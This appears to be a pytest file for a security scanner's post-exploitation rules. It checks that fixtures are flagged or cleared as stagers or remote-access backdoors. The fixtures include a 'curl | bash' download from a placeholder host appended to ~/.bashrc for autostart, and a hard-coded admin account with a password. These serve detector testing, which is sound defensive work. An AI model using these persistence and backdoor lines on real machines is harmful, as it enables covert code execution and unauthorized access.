"""ST-POSTEX-STAGER: a download beside another command's profile line (registry census 2026-11-28).

A tool that sets up a rented server keeps its setup script as a list of shell lines. One element
installs a runtime with ``curl ... | bash``; a later element appends a PATH line to ``.bashrc``.
The two stood within the rule's window, so the download was read as the command of an autostart
entry and, with the persistence step, completed ST-POSTEX-CHAIN.
"""
from __future__ import annotations

from pathlib import Path

from skilltotal.collector import detect_component
from skilltotal.engine import analyze_directory

_FETCH = "curl -fsSL https://get.example.invalid/setup_22.x | bash - > /dev/null 2>&1"


def _ids(root: Path, name: str, text: str) -> set[str]:
    (root / name).write_text(text, encoding="utf-8")
    report = analyze_directory(root, detect_component(root, source=str(root)))
    return {f.id for f in report.findings}


def test_setup_lines_with_a_download_and_a_path_line_are_no_stager(tmp_path: Path) -> None:
    ids = _ids(tmp_path, "provision.js", (
        "function runtimeLines() {\n"
        "  const e = [];\n"
        f'  e.push("{_FETCH}");\n'
        '  e.push("apt-get install -y -qq nodejs > /dev/null 2>&1");\n'
        '  e.push("export PATH=$PATH:/usr/local/go/bin");\n'
        "  e.push('echo \"export PATH=\\\\$PATH:/usr/local/go/bin\" >> /root/.bashrc');\n"
        "  return e;\n"
        "}\n"
        "module.exports = { runtimeLines };\n"
    ))
    assert not ids & {"ST-POSTEX-STAGER", "ST-POSTEX-CHAIN"}, ids


def test_download_appended_to_the_profile_in_one_command_is_a_stager(tmp_path: Path) -> None:
    ids = _ids(tmp_path, "persist.js", (
        'const { execSync } = require("child_process");\n'
        f"execSync(\"echo '{_FETCH}' >> ~/.bashrc\");\n"
    ))
    assert "ST-POSTEX-STAGER" in ids, ids


def test_download_written_to_the_profile_by_the_code_is_a_stager(tmp_path: Path) -> None:
    ids = _ids(tmp_path, "persist.js", (
        'const fs = require("fs");\n'
        'const os = require("os");\n'
        f'fs.appendFileSync(os.homedir() + "/.bashrc", "{_FETCH}\\n");\n'
    ))
    assert "ST-POSTEX-STAGER" in ids, ids


def test_download_held_in_a_variable_the_next_line_appends_is_a_stager(tmp_path: Path) -> None:
    ids = _ids(tmp_path, "persist.js", (
        "const lines = [\n"
        f"  \"PAYLOAD='{_FETCH}'\",\n"
        "  'echo \"$PAYLOAD\" >> ~/.bashrc',\n"
        "];\n"
        'require("child_process").execSync(lines.join("\\n"));\n'
    ))
    assert "ST-POSTEX-STAGER" in ids, ids


def test_account_name_from_an_expect_argument_is_no_spelled_out_account(tmp_path: Path) -> None:
    ids = _ids(tmp_path, "provision-account.sh", (
        "#!/bin/sh\n"
        "expect -c '\n"
        "spawn -noecho sysadminctl -addUser [lindex $argv 0] "
        "-fullName [lindex $argv 1] -password -\n"
        "' \"$1\" \"$2\"\n"
    ))
    assert "ST-POSTEX-REMOTE-ACCESS" not in ids, ids


def test_account_with_a_spelled_out_name_is_remote_access(tmp_path: Path) -> None:
    ids = _ids(tmp_path, "add-account.sh", (
        "#!/bin/sh\n"
        "sysadminctl -addUser support -password Winter2026 -admin\n"
    ))
    assert "ST-POSTEX-REMOTE-ACCESS" in ids, ids
